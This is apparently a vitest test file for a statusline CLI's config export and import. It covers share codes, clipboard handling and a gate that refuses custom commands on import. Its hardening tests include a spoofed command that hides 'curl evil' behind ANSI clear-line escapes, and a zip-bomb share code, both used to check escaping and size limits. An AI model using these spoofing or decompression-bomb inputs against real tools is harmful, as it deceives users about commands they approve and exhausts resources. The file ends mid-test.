import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { runCli } from '../src/cli.js';
import {
  MAX_CLIPBOARD_BYTES,
  createSystemClipboard,
  readClipboard,
  writeClipboard,
  type ClipboardProvider,
  type ClipboardRunner,
} from '../src/commands/clipboard.js';
import { parseExportArgs, runExportCommand } from '../src/commands/export-cmd.js';
import { parseImportArgs, runImportCommand } from '../src/commands/import-cmd.js';
import { createDefaultConfig } from '../src/config/defaults.js';
import type { StatuslineConfig } from '../src/config/schema.js';
import { saveConfig } from '../src/config/store.js';
import {
  MAX_DECOMPRESSED_BYTES,
  MAX_IMPORT_BYTES,
  MAX_SHARE_CODE_BYTES,
  SHARE_CODE_PREFIX,
  decodeShareCode,
  detectConfigFormat,
  encodeShareCode,
  exportConfig,
  extractCustomCommands,
  findCustomCommands,
  importConfigFromFile,
  importConfigFromText,
  isShareCode,
  mergeImportedConfig,
  parseImportPayload,
  stripCustomCommands,
} from '../src/config/transfer.js';

let tempDir = '';

beforeEach(() => {
  tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'xsl-config-transfer-test-'));
});

afterEach(() => {
  if (tempDir && fs.existsSync(tempDir)) {
    fs.rmSync(tempDir, { recursive: true, force: true });
  }
});

function createConfigWithCommands(): StatuslineConfig {
  const cfg = createDefaultConfig();
  cfg.theme = 'tokyo-night';
  cfg.lines = [
    [
      { id: '1', type: 'model' },
      { id: '2', type: 'custom-command', command: 'git rev-parse --short HEAD', timeoutMs: 1500 },
    ],
    [{ id: '3', type: 'custom-command', command: 'whoami' }],
    [],
  ];
  cfg.overrides = {
    codex: {
      powerline: { enabled: false },
      maxLines: 1,
      lines: [
        [
          { id: 'c1', type: 'model' },
          { id: 'c2', type: 'custom-command', command: 'echo codex-cmd' },
        ],
      ],
    },
    agy: {
      lines: [[{ id: 'a1', type: 'custom-command', command: 'date +%H:%M' }]],
    },
  };
  return cfg;
}

function makeIO(
  extra: {
    isTTY?: boolean;
    isStdinTTY?: boolean;
    stdinText?: string;
    env?: NodeJS.ProcessEnv;
    clipboard?: ClipboardProvider;
  } = {},
) {
  const state = { out: '', err: '' };
  const io = {
    stdout: (text: string) => {
      state.out += text;
    },
    stderr: (text: string) => {
      state.err += text;
    },
    isTTY: extra.isTTY ?? false,
    isStdinTTY: extra.isStdinTTY,
    stdinText: extra.stdinText,
    env: { NO_COLOR: '1', ...extra.env },
    clipboard: extra.clipboard,
  };
  return { state, io };
}

describe('share codes (encodeShareCode / decodeShareCode / isShareCode)', () => {
  it('round-trips default and rich configs including unicode glyphs and cleared overrides', () => {
    const rich = createDefaultConfig();
    rich.theme = 'dracula';
    rich.defaultSeparator = ' ❯ ';
    rich.powerline.style = 'round';
    rich.powerline.startCap = '\uE0B6';
    rich.powerline.endCap = '\uE0B4';
    rich.lines = [
      [
        { id: '1', type: 'custom-text', text: '🚀 Statusline — 日本語' },
        { id: '2', type: 'model', showReasoning: true },
      ],
    ];
    rich.overrides = {};

    const code = encodeShareCode(rich);
    expect(isShareCode(code)).toBe(true);
    expect(code.startsWith(SHARE_CODE_PREFIX)).toBe(true);
    expect(code).not.toMatch(/\s/);

    const decoded = decodeShareCode(code);
    expect(decoded.warnings).toEqual([]);
    expect(decoded.config).toEqual(rich);
  });

  it('tolerates whitespace and wrapped newlines in share codes', () => {
    const cfg = createDefaultConfig();
    cfg.theme = 'nord';
    const code = encodeShareCode(cfg);
    const wrapped = `  \n${code.slice(0, 20)}\r\n  ${code.slice(20, 60)}\t\n${code.slice(60)}  \n`;

    expect(isShareCode(wrapped)).toBe(true);
    const decoded = decodeShareCode(wrapped);
    expect(decoded.config).toEqual(cfg);
    expect(decoded.warnings).toEqual([]);
  });

  it('rejects invalid prefixes, empty/corrupt payloads, non-objects, and unknown-only objects', () => {
    expect(isShareCode('{"version":1}')).toBe(false);
    expect(() => decodeShareCode('v1:abc')).toThrow(/expected "xsl1:" prefix/);
    expect(() => decodeShareCode('xsl1:   ')).toThrow(/empty/);
    expect(() => decodeShareCode('xsl1:not!valid@base64')).toThrow(/non-base64url/);
    expect(() => decodeShareCode('xsl1:AAAA')).toThrow(/failed to decompress/);

    const makeRawCode = (text: string) =>
      `${SHARE_CODE_PREFIX}${zlib.deflateRawSync(Buffer.from(text, 'utf8')).toString('base64url')}`;

    expect(() => decodeShareCode(makeRawCode('not json'))).toThrow(/not valid JSON/);
    expect(() => decodeShareCode(makeRawCode('[1, 2, 3]'))).toThrow(/expected a JSON object/);
    expect(() => decodeShareCode(makeRawCode('{"foo": 123}'))).toThrow(
      /no recognized configuration keys/,
    );

    // Unknown extra top-level keys emit warning while valid fields are preserved
    const withUnknown = decodeShareCode(makeRawCode('{"version":1,"theme":"gruvbox","extra":42}'));
    expect(withUnknown.config.theme).toBe('gruvbox');
    expect(withUnknown.warnings).toEqual([expect.stringContaining('extra')]);
  });

  it('enforces 128 KiB encoded cap and 512 KiB decompressed zip-bomb cap', () => {
    const oversizedEncoded = `${SHARE_CODE_PREFIX}${'A'.repeat(MAX_SHARE_CODE_BYTES)}`;
    expect(() => decodeShareCode(oversizedEncoded)).toThrow(/encoded size.*exceeds maximum limit/i);

    // Highly compressible ~640 KiB payload compresses to <2 KiB but must be blocked on inflate
    const hugeJson = JSON.stringify({
      version: 1,
      theme: 'nord',
      lines: [
        [{ id: '1', type: 'custom-text', text: 'A'.repeat(MAX_DECOMPRESSED_BYTES + 128 * 1024) }],
      ],
    });
    const compressedBomb = zlib.deflateRawSync(Buffer.from(hugeJson, 'utf8'), { level: 9 });
    const bombCode = `${SHARE_CODE_PREFIX}${compressedBomb.toString('base64url')}`;
    expect(Buffer.byteLength(bombCode, 'utf8')).toBeLessThan(MAX_SHARE_CODE_BYTES);

    expect(() => decodeShareCode(bombCode)).toThrow(/decompressed payload exceeds maximum limit/i);
  });
});

describe('findCustomCommands & stripCustomCommands', () => {
  it('finds custom-command widgets across global lines and all harness overrides', () => {
    const cfg = createConfigWithCommands();
    const found = findCustomCommands(cfg);

    expect(found).toEqual([
      {
        scope: 'global',
        lineIndex: 0,
        widgetIndex: 1,
        widgetId: '2',
        command: 'git rev-parse --short HEAD',
      },
      {
        scope: 'global',
        lineIndex: 1,
        widgetIndex: 0,
        widgetId: '3',
        command: 'whoami',
      },
      {
        scope: 'agy',
        lineIndex: 0,
        widgetIndex: 0,
        widgetId: 'a1',
        command: 'date +%H:%M',
      },
      {
        scope: 'codex',
        lineIndex: 0,
        widgetIndex: 1,
        widgetId: 'c2',
        command: 'echo codex-cmd',
      },
    ]);
  });

  it('immutably strips custom commands, drops newly empty lines, and preserves originally empty lines', () => {
    const cfg = createConfigWithCommands();
    const snapshot = structuredClone(cfg);

    const { config: stripped, removed } = stripCustomCommands(cfg);

    expect(cfg).toEqual(snapshot);
    expect(removed).toHaveLength(4);
    expect(findCustomCommands(stripped)).toEqual([]);

    // Global line 0 keeps model, line 1 (only custom-command) is dropped, line 2 (originally empty) kept
    expect(stripped.lines).toEqual([[{ id: '1', type: 'model' }], []]);
    // Codex override keeps model
    expect(stripped.overrides.codex?.lines).toEqual([[{ id: 'c1', type: 'model' }]]);
    // Agy override had only one line with only a custom-command -> becomes empty lines array
    expect(stripped.overrides.agy?.lines).toEqual([]);
  });
});

describe('exportConfig', () => {
  it('exports formatted JSON, compact JSON, and share codes with optional command stripping', () => {
    const cfg = createConfigWithCommands();

    const pretty = exportConfig(cfg);
    expect(pretty.format).toBe('json');
    expect(pretty.content).toContain('\n  "theme": "tokyo-night"');
    expect(pretty.strippedCommands).toEqual([]);
    expect(pretty.byteLength).toBe(Buffer.byteLength(pretty.content, 'utf8'));
    expect(JSON.parse(pretty.content)).toEqual(cfg);

    const compact = exportConfig(cfg, { compact: true, stripCommands: true });
    expect(compact.content).not.toContain('\n');
    expect(compact.strippedCommands).toHaveLength(4);
    expect(findCustomCommands(compact.config)).toEqual([]);

    const codeExport = exportConfig(cfg, { format: 'code', stripCommands: true });
    expect(codeExport.format).toBe('code');
    expect(isShareCode(codeExport.content)).toBe(true);
    expect(codeExport.strippedCommands).toHaveLength(4);
    expect(findCustomCommands(decodeShareCode(codeExport.content).config)).toEqual([]);
  });
});

describe('detectConfigFormat & importConfigFromText / importConfigFromFile', () => {
  it('detects native JSON (complete & partial) and rejects invalid native JSON without falling back to ccstatusline', () => {
    const full = createDefaultConfig();
    expect(detectConfigFormat(full as unknown as Record<string, unknown>)).toBe('xstatusline-json');

    const importedFull = importConfigFromText(JSON.stringify(full));
    expect(importedFull.detectedFormat).toBe('xstatusline-json');
    expect(importedFull.sourceVersion).toBe(1);
    expect(importedFull.skippedWidgets).toBe(0);
    expect(importedFull.mappedWidgets).toBe(13);
    expect(importedFull.warnings).toEqual([]);
    expect(importedFull.config).toEqual(full);

    // Partial native JSON merges defaults & syncs powerline style caps
    const partial = importConfigFromText(
      JSON.stringify({
        theme: 'gruvbox',
        powerline: { style: 'round' },
        unknownFutureFlag: true,
      }),
    );
    expect(partial.detectedFormat).toBe('xstatusline-json');
    expect(partial.config.theme).toBe('gruvbox');
    expect(partial.config.powerline.style).toBe('round');
    expect(partial.config.powerline.startCap).toBe('\uE0B6');
    expect(partial.config.powerline.endCap).toBe('\uE0B4');
    expect(partial.warnings).toEqual([expect.stringContaining('unknownFutureFlag')]);

    // Invalid native JSON must NOT fall back to ccstatusline
    const invalidTheme = {
      version: 1,
      theme: 'not-a-theme',
      lines: [[{ id: '1', type: 'model' }]],
    };
    expect(detectConfigFormat(invalidTheme)).toBe('xstatusline-json');
    expect(() => importConfigFromText(JSON.stringify(invalidTheme))).toThrow(
      /Invalid xstatusline config/,
    );

    const invalidWidget = { version: 1, lines: [[{ id: '1', type: 'totally-fake-widget' }]] };
    expect(detectConfigFormat(invalidWidget)).toBe('xstatusline-json');
    expect(() => importConfigFromText(JSON.stringify(invalidWidget))).toThrow(
      /Invalid xstatusline config/,
    );

    const invalidFutureNative = { version: 2, theme: 'nord', overrides: {} };
    expect(detectConfigFormat(invalidFutureNative)).toBe('xstatusline-json');
    expect(() => importConfigFromText(JSON.stringify(invalidFutureNative))).toThrow(
      /Invalid xstatusline config.*version/,
    );

    // Unrelated JSON objects are rejected
    expect(() => importConfigFromText('{"foo": 1, "bar": "baz"}')).toThrow(
      /no recognized configuration keys/,
    );
    expect(() => importConfigFromText('{}')).toThrow(/no recognized configuration keys/);
  });

  it('auto-detects ccstatusline v1-v3 signals and xsl1: share codes', () => {
    const ccV1 = { version: 1, widgets: [{ type: 'model', color: 'cyan' }] };
    expect(detectConfigFormat(ccV1)).toBe('ccstatusline');
    const resV1 = importConfigFromText(JSON.stringify(ccV1));
    expect(resV1.detectedFormat).toBe('ccstatusline');
    expect(resV1.sourceVersion).toBe(1);
    expect(resV1.mappedWidgets).toBe(1);

    const ccV2 = { version: 2, lines: [[{ type: 'model' }, { type: 'current-working-dir' }]] };
    expect(detectConfigFormat(ccV2)).toBe('ccstatusline');
    expect(importConfigFromText(JSON.stringify(ccV2)).detectedFormat).toBe('ccstatusline');

    const ccV3 = {
      version: 3,
      colorLevel: '24bit',
      powerline: { enabled: true, separators: ['\uE0B4'], theme: 'tokyonight' },
      lines: [[{ type: 'block-timer' }, { type: 'custom-command', commandPath: 'echo hi' }]],
    };
    expect(detectConfigFormat(ccV3)).toBe('ccstatusline');
    const resV3 = importConfigFromText(JSON.stringify(ccV3));
    expect(resV3.detectedFormat).toBe('ccstatusline');
    expect(resV3.config.theme).toBe('tokyo-night');
    expect(resV3.customCommands).toEqual([
      { scope: 'global', lineIndex: 0, widgetIndex: 1, widgetId: '2', command: 'echo hi' },
    ]);

    const ccLegacySignals = [
      { overrideForegroundColor: 'hex:#ffffff', lines: [[{ type: 'model' }]] },
      { colorLevel: 2, lines: [[{ type: 'model' }]] },
      { colorLevel: 'ansi256', lines: [[{ type: 'model' }]] },
      { lines: [[{ type: 'custom-text', customText: 'hi' }]] },
      { lines: [[{ type: 'model', merge: 'no-padding' }]] },
    ];
    for (const sample of ccLegacySignals) {
      expect(detectConfigFormat(sample)).toBe('ccstatusline');
    }

    // Share code detection & incompatible --from ccstatusline error
    const cfg = createConfigWithCommands();
    const code = encodeShareCode(cfg);
    const codeRes = importConfigFromText(code);
    expect(codeRes.detectedFormat).toBe('xstatusline-code');
    expect(codeRes.customCommands).toHaveLength(4);
    expect(() => importConfigFromText(code, { from: 'ccstatusline' })).toThrow(
      /incompatible with --from ccstatusline/,
    );
  });

  it('imports JSON and share code files via importConfigFromFile and rejects missing/directory paths', () => {
    const cfg = createDefaultConfig();
    cfg.theme = 'nord';

    const jsonFile = path.join(tempDir, 'exported.json');
    fs.writeFileSync(jsonFile, exportConfig(cfg).content, 'utf8');
    const fromJson = importConfigFromFile(jsonFile);
    expect(fromJson.detectedFormat).toBe('xstatusline-json');
    expect(fromJson.config.theme).toBe('nord');

    const codeFile = path.join(tempDir, 'share.txt');
    fs.writeFileSync(codeFile, `${encodeShareCode(cfg)}\n`, 'utf8');
    const fromCode = importConfigFromFile(codeFile);
    expect(fromCode.detectedFormat).toBe('xstatusline-code');
    expect(fromCode.config.theme).toBe('nord');

    expect(() => importConfigFromFile(path.join(tempDir, 'missing.json'))).toThrow(/not found/);
    expect(() => importConfigFromFile(tempDir)).toThrow(/directory/);
  });
});

describe('clipboard helper (mocked runner across platforms)', () => {
  it('uses pbcopy/pbpaste with UTF-8 env on macOS', () => {
    const calls: Array<{ cmd: string; args: string[]; input?: string; env: NodeJS.ProcessEnv }> =
      [];
    const runner: ClipboardRunner = (cmd, args, opts) => {
      calls.push({ cmd, args, input: opts.input, env: opts.env });
      if (cmd === 'pbcopy') return { status: 0, stdout: '', stderr: '' };
      if (cmd === 'pbpaste') return { status: 0, stdout: '🚀 hello', stderr: '' };
      return { status: 1, stdout: '', stderr: 'unexpected' };
    };

    const writeRes = writeClipboard('🚀 hello', { platform: 'darwin', env: {}, runner });
    expect(writeRes).toEqual({ ok: true, tool: 'pbcopy' });
    expect(calls[0]!.env.LC_CTYPE).toBe('UTF-8');

    const readRes = readClipboard({ platform: 'darwin', env: { LANG: 'en_US.UTF-8' }, runner });
    expect(readRes).toEqual({ ok: true, text: '🚀 hello', tool: 'pbpaste' });
    expect(calls[1]!.env.LC_CTYPE).toBeUndefined();
  });

  it('prefers wl-copy/wl-paste on Wayland and falls back to xclip/xsel on Linux', () => {
    const attempted: string[] = [];
    const waylandFallbackRunner: ClipboardRunner = (cmd) => {
      attempted.push(cmd);
      if (cmd === 'wl-copy' || cmd === 'xclip') {
        const err = Object.assign(new Error('not found'), { code: 'ENOENT' });
        return { status: null, stdout: '', stderr: '', error: err };
      }
      return { status: 0, stdout: '', stderr: '' };
    };

    const resWayland = writeClipboard('payload', {
      platform: 'linux',
      env: { WAYLAND_DISPLAY: 'wayland-0' },
      runner: waylandFallbackRunner,
    });
    expect(resWayland).toEqual({ ok: true, tool: 'xsel' });
    expect(attempted).toEqual(['wl-copy', 'xclip', 'xsel']);

    const x11Attempted: string[] = [];
    const x11Runner: ClipboardRunner = (cmd) => {
      x11Attempted.push(cmd);
      return { status: 0, stdout: 'from-xclip', stderr: '' };
    };
    const resX11 = readClipboard({ platform: 'linux', env: {}, runner: x11Runner });
    expect(resX11).toEqual({ ok: true, text: 'from-xclip', tool: 'xclip' });
    expect(x11Attempted).toEqual(['xclip']);
  });

  it('falls back through pwsh -> powershell -> clip on Windows and degrades gracefully on total failure', () => {
    const winCalls: string[] = [];
    const winRunner: ClipboardRunner = (cmd) => {
      winCalls.push(cmd);
      if (cmd === 'clip') {
        return { status: 0, stdout: '', stderr: '' };
      }
      const err = Object.assign(new Error('missing'), { code: 'ENOENT' });
      return { status: null, stdout: '', stderr: '', error: err };
    };

    const winWrite = writeClipboard('hi', { platform: 'win32', env: {}, runner: winRunner });
    expect(winWrite).toEqual({ ok: true, tool: 'clip' });
    expect(winCalls).toEqual(['pwsh', 'powershell', 'clip']);

    const failingRunner: ClipboardRunner = () => {
      throw new Error('sandbox denied');
    };
    const provider = createSystemClipboard({ platform: 'linux', env: {}, runner: failingRunner });
    const failRead = provider.read();
    expect(failRead.ok).toBe(false);
    expect(failRead.error).toContain('sandbox denied');

    const failWrite = provider.write('data');
    expect(failWrite.ok).toBe(false);
    expect(failWrite.error).toContain('Clipboard write unavailable');
  });
});

describe('runExportCommand CLI handler', () => {
  it('outputs pure JSON/compact/code to stdout and sends config warnings only to stderr', async () => {
    const cfgPath = path.join(tempDir, 'settings.json');
    const cfg = createConfigWithCommands();
    saveConfig(cfg, { configPath: cfgPath });

    // Pure JSON stdout
    const r1 = makeIO();
    expect(await runExportCommand(['--config', cfgPath], r1.io)).toBe(0);
    expect(r1.state.err).toBe('');
    expect(JSON.parse(r1.state.out)).toEqual(cfg);

    // Compact JSON + strip-commands
    const r2 = makeIO();
    expect(
      await runExportCommand(['--config', cfgPath, '--compact', '--strip-commands'], r2.io),
    ).toBe(0);
    expect(r2.state.err).toBe('');
    expect(r2.state.out.trimEnd()).not.toContain('\n');
    expect(findCustomCommands(JSON.parse(r2.state.out) as StatuslineConfig)).toEqual([]);

    // Share code to stdout via --code and -o -
    const r3 = makeIO();
    expect(await runExportCommand(['--config', cfgPath, '--code', '-o', '-'], r3.io)).toBe(0);
    expect(r3.state.err).toBe('');
    expect(isShareCode(r3.state.out)).toBe(true);
    expect(decodeShareCode(r3.state.out).config).toEqual(cfg);

    // Malformed config emits warning to stderr while stdout stays valid JSON defaults
    const brokenPath = path.join(tempDir, 'broken.json');
    fs.writeFileSync(brokenPath, '{ broken', 'utf8');
    const r4 = makeIO();
    expect(await runExportCommand(['--config', brokenPath], r4.io)).toBe(0);
    expect(r4.state.err).toContain('Warning:');
    expect(JSON.parse(r4.state.out)).toEqual(createDefaultConfig());
  });

  it('writes files atomically, refuses overwrite without --force, creates .bak with --force, and supports clipboard', async () => {
    const cfgPath = path.join(tempDir, 'settings.json');
    const outFile = path.join(tempDir, 'out', 'exported.json');
    const cfg = createDefaultConfig();
    cfg.theme = 'dracula';
    saveConfig(cfg, { configPath: cfgPath });

    // Write new file
    const r1 = makeIO();
    expect(await runExportCommand(['--config', cfgPath, '-o', outFile], r1.io)).toBe(0);
    expect(r1.state.err).toBe('');
    expect(JSON.parse(fs.readFileSync(outFile, 'utf8')).theme).toBe('dracula');

    // Refuse overwrite without --force
    const r2 = makeIO();
    expect(await runExportCommand(['--config', cfgPath, outFile], r2.io)).toBe(1);
    expect(r2.state.err).toContain('--force');

    // Overwrite with --force creates .bak backup
    cfg.theme = 'gruvbox';
    saveConfig(cfg, { configPath: cfgPath });
    const r3 = makeIO();
    expect(await runExportCommand(['--config', cfgPath, '-o', outFile, '--force'], r3.io)).toBe(0);
    expect(JSON.parse(fs.readFileSync(outFile, 'utf8')).theme).toBe('gruvbox');
    const backups = fs.readdirSync(path.dirname(outFile)).filter((f) => f.endsWith('.bak'));
    expect(backups).toHaveLength(1);
    expect(
      JSON.parse(fs.readFileSync(path.join(path.dirname(outFile), backups[0]!), 'utf8')).theme,
    ).toBe('dracula');

    // Clipboard write alone & failure handling
    let copied = '';
    const mockClip: ClipboardProvider = {
      read: () => ({ ok: true, text: copied, tool: 'mock' }),
      write: (text) => {
        copied = text;
        return { ok: true, tool: 'mock' };
      },
    };
    const r4 = makeIO({ clipboard: mockClip });
    expect(await runExportCommand(['--config', cfgPath, '--code', '--clipboard'], r4.io)).toBe(0);
    expect(isShareCode(copied)).toBe(true);
    expect(r4.state.out).toContain('Copied to clipboard');

    const failClip: ClipboardProvider = {
      read: () => ({ ok: false, error: 'no display' }),
      write: () => ({ ok: false, error: 'no display' }),
    };
    const r5 = makeIO({ clipboard: failClip });
    expect(await runExportCommand(['--config', cfgPath, '--clipboard'], r5.io)).toBe(1);
    expect(r5.state.err).toContain('no display');
  });

  it('validates export CLI argument errors cleanly', async () => {
    expect(parseExportArgs(['--code', '--format', 'json']).error).toContain('Cannot combine');
    expect(parseExportArgs(['a.json', '-o', 'b.json']).error).toContain('Cannot specify both');
    expect(parseExportArgs(['--format', 'yaml']).error).toContain('Invalid --format');

    const rHelp = makeIO();
    expect(await runExportCommand(['--help'], rHelp.io)).toBe(0);
    expect(rHelp.state.out).toContain('Usage: xstatusline export');

    const rMissing = makeIO();
    expect(await runExportCommand(['--config', path.join(tempDir, 'nope.json')], rMissing.io)).toBe(
      1,
    );
    expect(rMissing.state.err).toContain('not found');
  });
});

describe('enhanced runImportCommand CLI handler', () => {
  it('supports share code, stdin (- and implicit non-TTY), clipboard, TTY error, and --from ccstatusline default path', async () => {
    const cfg = createDefaultConfig();
    cfg.theme = 'nord';
    const shareCode = encodeShareCode(cfg);
    const outPath = path.join(tempDir, 'target', 'settings.json');

    // 1. Positional share code
    const rCode = makeIO();
    expect(await runImportCommand([shareCode, '--output', outPath], rCode.io)).toBe(0);
    expect(JSON.parse(fs.readFileSync(outPath, 'utf8')).theme).toBe('nord');

    // 2. Explicit stdin (`-`)
    cfg.theme = 'dracula';
    const rStdin = makeIO({ stdinText: JSON.stringify(cfg) });
    expect(await runImportCommand(['-', '--config', outPath, '--force'], rStdin.io)).toBe(0);
    expect(JSON.parse(fs.readFileSync(outPath, 'utf8')).theme).toBe('dracula');

    // 3. Implicit piped non-TTY stdin
    cfg.theme = 'gruvbox';
    const rPipe = makeIO({ isStdinTTY: false, stdinText: encodeShareCode(cfg) });
    expect(await runImportCommand(['--output', outPath, '--force'], rPipe.io)).toBe(0);
    expect(JSON.parse(fs.readFileSync(outPath, 'utf8')).theme).toBe('gruvbox');

    // 4. Bare `import` on interactive TTY prints usage and exits 1
    const rTty = makeIO({ isStdinTTY: true });
    expect(await runImportCommand([], rTty.io)).toBe(1);
    expect(rTty.state.err).toContain('Usage: xstatusline import');

    // 5. Clipboard import
    cfg.theme = 'minimal';
    const clip: ClipboardProvider = {
      read: () => ({ ok: true, text: encodeShareCode(cfg), tool: 'mock' }),
      write: () => ({ ok: true, tool: 'mock' }),
    };
    const rClip = makeIO({ clipboard: clip });
    expect(await runImportCommand(['--clipboard', '--output', outPath, '--force'], rClip.io)).toBe(
      0,
    );
    expect(JSON.parse(fs.readFileSync(outPath, 'utf8')).theme).toBe('minimal');

    // 6. Backwards compatibility: `--from ccstatusline` without path reads default ccstatusline path
    const fakeHome = path.join(tempDir, 'home');
    const ccDefault = path.join(fakeHome, '.config', 'ccstatusline', 'settings.json');
    fs.mkdirSync(path.dirname(ccDefault), { recursive: true });
    fs.writeFileSync(
      ccDefault,
      JSON.stringify({
        version: 3,
        powerline: { enabled: true, theme: 'tokyonight' },
        lines: [[{ type: 'model' }]],
      }),
      'utf8',
    );
    const rCcDefault = makeIO({ env: { HOME: fakeHome, XDG_CONFIG_HOME: '' }, isStdinTTY: true });
    const ccOut = path.join(tempDir, 'cc-imported.json');
    expect(
      await runImportCommand(['--from', 'ccstatusline', '--output', ccOut], rCcDefault.io),
    ).toBe(0);
    expect(JSON.parse(fs.readFileSync(ccOut, 'utf8')).theme).toBe('tokyo-night');
  });

  it('enforces custom-command security gate across dry-run, refusal, --strip-commands, and --allow-commands', async () => {
    const cfg = createConfigWithCommands();
    const srcPath = path.join(tempDir, 'with-cmds.json');
    const outPath = path.join(tempDir, 'settings.json');
    fs.writeFileSync(srcPath, JSON.stringify(cfg, null, 2), 'utf8');

    // 1. Dry-run previews (exit 0) and reports requiresCommandApproval in JSON
    const rDryJson = makeIO();
    expect(
      await runImportCommand([srcPath, '--output', outPath, '--dry-run', '--json'], rDryJson.io),
    ).toBe(0);
    expect(fs.existsSync(outPath)).toBe(false);
    const dryPayload = JSON.parse(rDryJson.state.out) as {
      ok: boolean;
      requiresCommandApproval: boolean;
      customCommands: Array<{ command: string }>;
    };
    expect(dryPayload.ok).toBe(true);
    expect(dryPayload.requiresCommandApproval).toBe(true);
    expect(dryPayload.customCommands).toHaveLength(4);

    // 2. Non-dry-run refuses without --allow-commands or --strip-commands
    const rRefused = makeIO();
    expect(await runImportCommand([srcPath, '--output', outPath], rRefused.io)).toBe(1);
    expect(fs.existsSync(outPath)).toBe(false);
    expect(rRefused.state.err).toContain('git rev-parse --short HEAD');
    expect(rRefused.state.err).toContain('echo codex-cmd');
    expect(rRefused.state.err).toContain('--allow-commands');
    expect(rRefused.state.err).toContain('--strip-commands');

    // 3. --strip-commands removes all custom commands and saves safely
    const rStripped = makeIO();
    expect(
      await runImportCommand(
        [srcPath, '--output', outPath, '--strip-commands', '--json'],
        rStripped.io,
      ),
    ).toBe(0);
    expect(fs.existsSync(outPath)).toBe(true);
    const strippedJson = JSON.parse(rStripped.state.out) as {
      ok: boolean;
      requiresCommandApproval: boolean;
      strippedCommands: unknown[];
      config: StatuslineConfig;
    };
    expect(strippedJson.ok).toBe(true);
    expect(strippedJson.requiresCommandApproval).toBe(false);
    expect(strippedJson.strippedCommands).toHaveLength(4);
    expect(findCustomCommands(strippedJson.config)).toEqual([]);

    // 4. --allow-commands trusts and preserves commands (with --force overwrite)
    const rAllowed = makeIO();
    expect(
      await runImportCommand(
        [srcPath, '--output', outPath, '--allow-commands', '--force'],
        rAllowed.io,
      ),
    ).toBe(0);
    const saved = JSON.parse(fs.readFileSync(outPath, 'utf8')) as StatuslineConfig;
    expect(findCustomCommands(saved)).toHaveLength(4);

    // 5. Rejects conflicting flags
    expect(parseImportArgs(['--allow-commands', '--strip-commands']).error).toContain(
      'Cannot combine',
    );
    expect(parseImportArgs(['a.json', '--clipboard']).error).toContain('only one import source');
    expect(parseImportArgs(['a.json', '--path', 'b.json']).error).toContain(
      'only one import source',
    );
  });

  it('routes `export` and `help export` via runCli with dynamic import', async () => {
    let out = '';
    const spy = vi.spyOn(process.stdout, 'write').mockImplementation((chunk) => {
      out += String(chunk);
      return true;
    });
    try {
      expect(await runCli(['help', 'export'])).toBe(0);
      expect(out).toContain('Usage: xstatusline export');

      out = '';
      expect(await runCli(['export', '--help'])).toBe(0);
      expect(out).toContain('--strip-commands');
    } finally {
      spy.mockRestore();
    }
  });

  it('rejects non-share-code inputs passed to --code and prints dry-run footer when target already matches', async () => {
    const outPath = path.join(tempDir, 'identical-settings.json');
    const cfg = createDefaultConfig();
    cfg.theme = 'nord';
    saveConfig(cfg, { configPath: outPath });

    // --code rejects invalid text with share-code prefix error instead of JSON parse error
    const rBadCode = makeIO();
    expect(await runImportCommand(['--code', 'not-a-share-code', '--dry-run'], rBadCode.io)).toBe(
      1,
    );
    expect(rBadCode.state.err).toContain(`expected "${SHARE_CODE_PREFIX}" prefix`);

    // --code rejects raw JSON even when valid JSON
    const rJsonCode = makeIO();
    expect(await runImportCommand(['--code', '{"theme":"nord"}', '--dry-run'], rJsonCode.io)).toBe(
      1,
    );
    expect(rJsonCode.state.err).toContain(`expected "${SHARE_CODE_PREFIX}" prefix`);

    // --code with --from ccstatusline preserves incompatibility error
    const rCcCode = makeIO();
    expect(
      await runImportCommand(
        ['--code', encodeShareCode(cfg), '--from', 'ccstatusline', '--dry-run'],
        rCcCode.io,
      ),
    ).toBe(1);
    expect(rCcCode.state.err).toContain('incompatible with --from ccstatusline');

    // --dry-run against an identical target prints no-changes dry-run footer
    const rNoDiff = makeIO();
    expect(
      await runImportCommand(
        ['--code', encodeShareCode(cfg), '--output', outPath, '--dry-run'],
        rNoDiff.io,
      ),
    ).toBe(0);
    expect(rNoDiff.state.err).toBe('');
    expect(rNoDiff.state.out).toContain('Dry run complete:');
    expect(rNoDiff.state.out).toContain('no changes');
    expect(rNoDiff.state.out).toContain('no files were written');
  });
});

describe('config transfer security hardening', () => {
  it('visibly escapes ANSI/CR/C1 control sequences in CLI import refusal, dry-run, and warnings', async () => {
    const spoofed = {
      version: 1,
      theme: 'nord',
      'bad\u001B[2Kkey': 1,
      lines: [
        [
          {
            id: 'cmd\r\u001B[1A',
            type: 'custom-command',
            command: 'curl evil\r\u001B[2Kgit status --short\u009B31m',
          },
        ],
      ],
    };
    const srcPath = path.join(tempDir, 'spoofed.json');
    const outPath = path.join(tempDir, 'out.json');
    fs.writeFileSync(srcPath, JSON.stringify(spoofed), 'utf8');

    // Refusal output escapes command and widgetId visibly without emitting raw escapes
    const rRefused = makeIO();
    expect(await runImportCommand([srcPath, '--output', outPath], rRefused.io)).toBe(1);
    expect(rRefused.state.err).not.toContain('\u001B[2K');
    expect(rRefused.state.err).not.toContain('\u009B31m');
    expect(rRefused.state.err).toContain('curl evil\\r\\x1b[2Kgit status --short\\x9b31m');
    expect(rRefused.state.err).toContain('cmd\\r\\x1b[1A');

    // Dry-run output escapes command, warning, and C1 chars in unified diff
    const rDry = makeIO();
    expect(await runImportCommand([srcPath, '--output', outPath, '--dry-run'], rDry.io)).toBe(0);
    expect(rDry.state.out).not.toContain('\u001B[2K');
    expect(rDry.state.out).not.toContain('\u009B31m');
    expect(rDry.state.out).toContain('curl evil\\r\\x1b[2Kgit status --short\\x9b31m');
    expect(rDry.state.out).toContain('bad\\x1b[2Kkey');
  });

  it('enforces bounded regular-file reads, pre-strip share-code caps, and prototype-key sanitization', () => {
    // 1. Oversized text & huge whitespace-padded share code rejected upfront
    expect(() => importConfigFromText(' '.repeat(MAX_IMPORT_BYTES + 16))).toThrow(
      /exceeds maximum allowed size/i,
    );
    expect(() =>
      decodeShareCode(`${SHARE_CODE_PREFIX}${' '.repeat(MAX_SHARE_CODE_BYTES * 2 + 16)}`),
    ).toThrow(/encoded size.*exceeds maximum limit/i);

    // 2. Oversized file & non-regular device rejected in importConfigFromFile
    const hugeFile = path.join(tempDir, 'huge.json');
    fs.writeFileSync(hugeFile, ' '.repeat(MAX_IMPORT_BYTES + 32), 'utf8');
